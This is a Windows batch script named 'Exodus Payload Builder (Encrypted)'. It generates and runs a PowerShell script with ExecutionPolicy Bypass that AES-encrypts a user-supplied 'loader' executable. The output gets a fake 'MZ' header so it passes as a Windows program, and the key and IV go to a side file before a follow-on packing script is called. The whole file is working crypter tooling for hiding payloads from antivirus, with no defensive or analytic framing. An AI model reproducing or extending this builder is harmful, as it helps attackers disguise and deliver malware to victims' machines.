@echo off
echo ==========================================
echo    Exodus Payload Builder (Encrypted)
echo ==========================================
echo.

set "EXTRA_DIR=%~dp0"
set "SRC_EXE=%EXTRA_DIR%123_src.exe"
set "ENC_EXE=%EXTRA_DIR%123.exe"

set /p INPUT_EXE=Path to plain .exe file (e.g. C:\build\loader.exe):

if not exist "%INPUT_EXE%" (
  echo ERROR: File not found: %INPUT_EXE%
  pause
  exit /b 1
)

copy /Y "%INPUT_EXE%" "%SRC_EXE%" >nul
echo Copied to 123_src.exe

echo === Step 0: Encrypt 123_src.exe → 123.exe on disk ===

set "PS1=%TEMP%\enc_payload.ps1"

echo $src = '%SRC_EXE%'                                                                > "%PS1%"
echo $dst = '%ENC_EXE%'                                                                >> "%PS1%"
echo $keyFile = '%EXTRA_DIR%payload_key.json'                                          >> "%PS1%"
echo $rng = [Security.Cryptography.RandomNumberGenerator]::Create()                   >> "%PS1%"
echo $key = New-Object byte[] 32                                                       >> "%PS1%"
echo $iv  = New-Object byte[] 16                                                       >> "%PS1%"
echo $rng.GetBytes($key)                                                               >> "%PS1%"
echo $rng.GetBytes($iv)                                                                >> "%PS1%"
echo $aes = [Security.Cryptography.Aes]::Create()                                     >> "%PS1%"
echo $aes.Key = $key                                                                   >> "%PS1%"
echo $aes.IV  = $iv                                                                    >> "%PS1%"
echo $aes.Mode = [Security.Cryptography.CipherMode]::CBC                              >> "%PS1%"
echo $aes.Padding = [Security.Cryptography.PaddingMode]::PKCS7                        >> "%PS1%"
echo $plain = [IO.File]::ReadAllBytes($src)                                            >> "%PS1%"
echo $enc = $aes.CreateEncryptor().TransformFinalBlock($plain, 0, $plain.Length)      >> "%PS1%"
echo $header = New-Object byte[] 64                                                    >> "%PS1%"
echo $rng.GetBytes($header)                                                            >> "%PS1%"
echo $header[0] = 0x4D                                                                 >> "%PS1%"
echo $header[1] = 0x5A                                                                 >> "%PS1%"
echo $out = $header + $enc                                                             >> "%PS1%"
echo [IO.File]::WriteAllBytes($dst, $out)                                              >> "%PS1%"
echo $k = [Convert]::ToBase64String($key)                                              >> "%PS1%"
echo $i = [Convert]::ToBase64String($iv)                                               >> "%PS1%"
echo $cfg = [pscustomobject]@{key=$k; iv=$i} ^| ConvertTo-Json -Compress              >> "%PS1%"
echo [IO.File]::WriteAllText($keyFile, $cfg)                                           >> "%PS1%"
echo Write-Host ('  plain: ' + $plain.Length + ' bytes, encrypted: ' + $out.Length + ' bytes') >> "%PS1%"

powershell -NoProfile -ExecutionPolicy Bypass -File "%PS1%"
if errorlevel 1 (
  echo ERROR: encryption failed
  pause
  exit /b 1
)
echo Step 0 done.

echo.
set "EXE_PATH=%ENC_EXE%"
call "%EXTRA_DIR%build_and_pack.bat"
